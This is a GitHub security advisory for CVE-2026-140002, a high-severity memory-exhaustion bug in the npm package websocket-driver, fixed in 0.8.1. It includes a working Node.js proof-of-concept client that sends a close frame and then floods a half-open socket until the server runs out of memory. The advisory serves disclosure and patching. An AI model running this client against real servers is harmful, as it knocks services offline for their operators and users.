---
id: "ghsa-v674-7268-hvqh"
title: "GHSA-v674-7268-hvqh: websocket-driver: Memory exhaustion triggered by buffering of data received after socket is closed"
aliases:
  - "GHSA-v674-7268-hvqh"
  - "CVE-2026-140002"
order: 79738798
ghsa:
  id: "GHSA-v674-7268-hvqh"
  severity: "HIGH"
  published: "2026-12-01T19:10:56Z"
  modified: "2026-12-01T19:10:57Z"
  ecosystems:
    - "npm"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-770"
---

# GHSA-v674-7268-hvqh: websocket-driver: Memory exhaustion triggered by buffering of data received after socket is closed

| Field | Value |
| --- | --- |
| Advisory | GHSA-v674-7268-hvqh |
| Aliases | CVE-2026-140002 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-01T19:10:56Z |
| Modified | 2026-12-01T19:10:57Z |
| Reviewed by GitHub | 2026-12-01T19:10:56Z |
| Published by NVD | 2026-11-30T22:17:29Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | websocket-driver | introduced 0, fixed 0.8.1 |  |

## Details

##### Summary

A WebSocket server implemented using `websocket-driver` can be made to buffer data in memory indefinitely by a client that connects, sends a single close frame, and then leaves its side of the connection open while it continues to send more data over the connection.

##### Details

When used as documented, a server handles WebSocket connections by piping all bytes received over a TCP socket into the `driver` object provided by this library. On receipt of a WebSocket close frame, the driver emits a `close` event, which the caller should handle by closing the TCP socket. However, since TCP allows sockets to remain half-open, the client can keep its side of the socket open and keep sending data. Due to the state the driver enters after the `close` event, this data will be buffered in memory but never consumed by the parser. An attacker can exploit this by sending an indefinite stream of bytes over the socket until it causes the server to run out of memory.

This has been mitigated by destroying the buffer when the socket undergoes any failure event, including an explicit close. The buffer is dereferenced and no further data will be added to it, and it should eventually be garbage collected along with the rest of the connection objects.

##### Proof of concept

Given a server accepting WebSocket connections using `websocket-driver`:

```js
const net = require("net")
const websocket = require("websocket-driver")

const server = net.createServer((connection) => {
  let driver = websocket.server({ maxLength: 1024 })

  driver.on("connect", () => {
    if (websocket.isWebSocket(driver)) driver.start()
  })

  driver.on("close", () => connection.end())
  connection.pipe(driver.io).pipe(connection)
})

server.listen(5083, "127.0.0.1")
```

A client can connect to this server, send a WebSocket close frame, and then keep sending more data over the same connection, after the server has closed its side of the connection.

```js
const net = require("net")

let socket = net.connect({ port: 5083, host: "127.0.0.1", allowHalfOpen: true })

socket.write(
  "GET / HTTP/1.1\r\n" +
  "Host: 127.0.0.1\r\n" +
  "Connection: Upgrade\r\n" +
  "Upgrade: websocket\r\n" +
  `Sec-WebSocket-Key: ${btoa("the sample nonce")}\r\n` +
  "Sec-WebSocket-Version: 13\r\n" +
  "\r\n"
)

socket.once("data", () => {
  // masked Close frame, empty payload
  socket.write(Buffer.from([0x88, 0x80, 0x00, 0x00, 0x00, 0x00]))
  
  // send arbitrary data
  let chunk = Buffer.alloc(2 ** 20)
  setInterval(() => socket.write(chunk), 100)
})
```

If this client is left running, the server's memory use will continue to grow indefinitely.

##### Impact

A server using `websocket-driver` can be made to run out of memory and crash by an unauthenticated remote attacker by sending sufficient data over a single socket.

## References

- WEB: <https://github.com/faye/websocket-driver-node/security/advisories/GHSA-v674-7268-hvqh>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140002>
- WEB: <https://github.com/faye/websocket-driver-node/commit/189e7b7e75d49e61f2589da995de6e7323db6284>
- PACKAGE: <https://github.com/faye/websocket-driver-node>
